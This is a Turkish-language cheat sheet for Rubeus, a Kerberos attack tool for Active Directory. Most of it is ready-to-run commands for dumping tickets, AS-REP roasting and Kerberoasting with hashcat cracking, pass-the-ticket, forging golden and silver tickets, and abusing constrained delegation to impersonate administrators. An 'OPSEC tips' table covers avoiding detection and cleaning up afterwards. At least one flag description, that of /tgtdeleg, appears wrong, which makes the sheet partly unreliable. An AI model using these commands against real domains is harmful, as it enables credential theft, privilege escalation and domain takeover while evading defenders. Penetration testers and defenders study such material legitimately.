
# Rubeus Hızlı Başvuru Rehberi

> Rubeus, Active Directory ortamlarında Kerberos saldırıları ve istismarı için geliştirilmiş bir C# aracıdır.

---

## Toplama ve Keşif (Harvesting & Enumeration)

```cmd
# Oturumlardan TGT biletlerini topla
Rubeus.exe harvest /interval:30

# Bellekteki mevcut Kerberos biletlerini listele
Rubeus.exe triage

# Bellekteki tüm biletleri dışa aktar (yönetici yetkisi gerekir)
Rubeus.exe dump

# Belirli bir kullanıcıya ait biletleri dışa aktar
Rubeus.exe dump /user:administrator

# Belirli bir servise ait biletleri dışa aktar
Rubeus.exe dump /service:krbtgt
```

---

## AS-REP Roasting

```cmd
# Kerberos ön kimlik doğrulaması (pre-auth) gerektirmeyen kullanıcıları bul
Rubeus.exe asreproast

# Belirli bir kullanıcıyı hedefle
Rubeus.exe asreproast /user:targetuser

# Dosyaya kaydet (hashcat formatında)
Rubeus.exe asreproast /format:hashcat /outfile:hashes.txt

# Belirli bir Domain Controller kullan
Rubeus.exe asreproast /dc:dc01.domain.local /format:hashcat
```

Hashcat ile kırma:
```bash
hashcat -m 18200 hashes.txt wordlist.txt
```

---

## Kerberoasting

```cmd
# Tüm Kerberoastable hesapları hedefle
Rubeus.exe kerberoast

# Belirli bir kullanıcıyı hedefle
Rubeus.exe kerberoast /user:svcaccount

# Hashcat formatında dosyaya kaydet
Rubeus.exe kerberoast /format:hashcat /outfile:kerb_hashes.txt

# Yalnızca AES ile şifrelenmiş biletleri hedefle
Rubeus.exe kerberoast /tgtdeleg
```

Hashcat ile kırma:
```bash
hashcat -m 13100 kerb_hashes.txt wordlist.txt
```

---

## Pass-the-Ticket (PTT)

```cmd
# Bir bileti (.kirbi dosyası) belleğe aktar
Rubeus.exe ptt /ticket:ticket.kirbi

# Base64 kodlu bir bileti belleğe aktar
Rubeus.exe ptt /ticket:<base64>

# Mevcut oturumdaki tüm biletleri temizle
Rubeus.exe purge

# Ayrı bir ağ oturumu oluştur ve bileti enjekte et
Rubeus.exe createnetonly /program:cmd.exe
Rubeus.exe ptt /ticket:ticket.kirbi /luid:0x1234ab
```

---

## Overpass-the-Hash / TGT İsteme (Ask TGT)

```cmd
# NTLM hash kullanarak TGT iste
Rubeus.exe asktgt /user:admin /rc4:<ntlm_hash> /ptt

# AES256 anahtarı kullanarak TGT iste
Rubeus.exe asktgt /user:admin /aes256:<aes_key> /ptt

# TGT iste ve dosyaya kaydet
Rubeus.exe asktgt /user:admin /rc4:<ntlm_hash> /outfile:admin.kirbi

# Başka bir domain için TGT iste
Rubeus.exe asktgt /user:admin /domain:target.local /rc4:<ntlm_hash> /ptt
```

---

## Servis Bileti İsteme (TGS)

```cmd
# Mevcut TGT ile TGS iste
Rubeus.exe asktgs /ticket:tgt.kirbi /service:cifs/fileserver.domain.local /ptt

# Kimlik bilgileri ile TGS iste
Rubeus.exe asktgs /user:admin /rc4:<hash> /service:http/webserver.domain.local /ptt
```

---

## Golden ve Silver Biletler

```cmd
# Golden Ticket oluştur (krbtgt hash gerekir)
Rubeus.exe golden /rc4:<krbtgt_ntlm> /domain:domain.local /sid:S-1-5-21-... /user:fakeadmin /ptt

# Silver Ticket oluştur (servis hesabı hash'i gerekir)
Rubeus.exe silver /rc4:<service_ntlm> /domain:domain.local /sid:S-1-5-21-... /user:fakeadmin /service:cifs/server /ptt
```

---

## S4U (Kısıtlı Delegasyon İstismarı)

```cmd
# S4U2Self + S4U2Proxy — bir servis için kullanıcıyı taklit et (impersonate)
Rubeus.exe s4u /user:svcaccount /rc4:<hash> /impersonateuser:administrator /msdsspn:cifs/target.domain.local /ptt

# Mevcut bir TGT ile S4U
Rubeus.exe s4u /ticket:tgt.kirbi /impersonateuser:administrator /msdsspn:cifs/target.domain.local /ptt

# Ek hedef SPN ile S4U (altservice)
Rubeus.exe s4u /user:svcaccount /rc4:<hash> /impersonateuser:admin /msdsspn:cifs/target /altservice:host /ptt
```

---

## Bilet Yenileme ve İzleme

```cmd
# Süresi dolmadan önce TGT yenile
Rubeus.exe renew /ticket:tgt.kirbi /ptt

# Arka planda otomatik yenile (oturumu canlı tut)
Rubeus.exe renew /ticket:tgt.kirbi /autorenew

# Yeni oluşturulan TGT biletlerini izle
Rubeus.exe monitor /interval:5 /targetuser:administrator
```

---

## Bilet Kodlama / Çözümleme (Encode / Decode)

```cmd
# Bir .kirbi biletini base64 formatına kodla
Rubeus.exe encode /ticket:ticket.kirbi

# Bilet içeriğini incele
Rubeus.exe describe /ticket:ticket.kirbi
Rubeus.exe describe /ticket:<base64>
```

---

## OPSEC İpuçları

| İpucu | Neden |
|-------|-------|
| Mümkün olan yerlerde `/opsec` parametresini kullanın | Varsayılan olarak RC4 bileti ister — tespit edilmemek için AES isteyin |
| `/enctype:aes256` kullanın | Modern ortamlarda AES, RC4'e göre daha az dikkat çeker |
| PTT öncesi `createnetonly` kullanın | Mevcut oturumları etkilemekten kaçınır |
| `/luid` olmadan `dump` kullanmaktan kaçının | Tüm biletleri dışa aktarmak gürültülüdür |
| İşlem sonrası `purge` ile temizlik yapın | Kullanım sonrası enjekte edilen biletleri temizler |

---

## Sık Kullanılan Parametreler

| Parametre | Açıklama |
|-----------|----------|
| `/ptt` | Bileti doğrudan belleğe enjekte eder |
| `/outfile:` | Bileti dosyaya kaydeder |
| `/domain:` | Hedef domain'i belirtir |
| `/dc:` | Domain Controller'ı belirtir |
| `/user:` | Hedef kullanıcı adı |
| `/rc4:` | NTLM/RC4 hash değeri |
| `/aes256:` | AES-256 anahtarı |
| `/sid:` | Domain SID değeri |
| `/luid:` | Oturum kimliği (Logon Session ID) |
| `/format:hashcat` | Hashcat ile kırmaya uygun çıktı verir |
| `/nowrap` | Base64 çıktısını satırlara bölmez |
